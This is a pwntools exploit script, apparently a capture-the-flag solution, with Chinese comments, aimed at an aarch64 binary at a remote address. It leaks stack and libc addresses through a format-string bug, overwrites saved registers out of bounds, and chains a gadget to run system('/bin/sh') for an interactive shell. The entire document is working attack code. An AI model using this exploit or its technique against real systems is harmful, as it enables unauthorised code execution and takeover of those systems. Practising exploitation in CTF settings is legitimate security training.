#!/usr/bin/env python3
from pwn import *

context.arch = 'aarch64'
context.log_level = 'debug'


def start():
    # return process(['qemu-aarch64-static', '-L', 'src', 'src/pwn'])
    return remote('115.231.235.113', 30025)

def write(p, idx, val):                           # 越界写：slot[idx] = val
    p.sendlineafter(b'> ', b'1')
    p.sendlineafter(b'idx: ', str(idx).encode())
    p.sendlineafter(b'val: ', str(val).encode())

def main():
    p = start()
    # 泄露：%8$p = main_sp，%23$p = main 的 saved x30（libc 内返回点）
    p.sendlineafter(b'> ', b'2')
    p.sendafter(b'log: ', b'%8$p.%23$p'.ljust(64, b'\x00'))
    main_sp, libc_ret = [int(x, 16) for x in p.recvline().strip().split(b'.')]

    libc = libc_ret - 0x276c4                     # 返回点偏移
    log.info('libc base = %#x', libc)

    # 越界写 main 尾声要恢复的寄存器（slot[11..13]）
    write(p, 11, libc + 0x285c8)                  # x30 = mov x0, x19; blr x20
    write(p, 12, libc + 0x14d420)                 # x19 = "/bin/sh"
    write(p, 13, libc + 0x489d0)                  # x20 = system

    # leave → vuln 返回 → main 恢复寄存器 → ret 进 gadget → system("/bin/sh")
    p.sendlineafter(b'> ', b'3')
    p.recvuntil(b'bye\n')
    p.interactive()

if __name__ == '__main__':
    main()
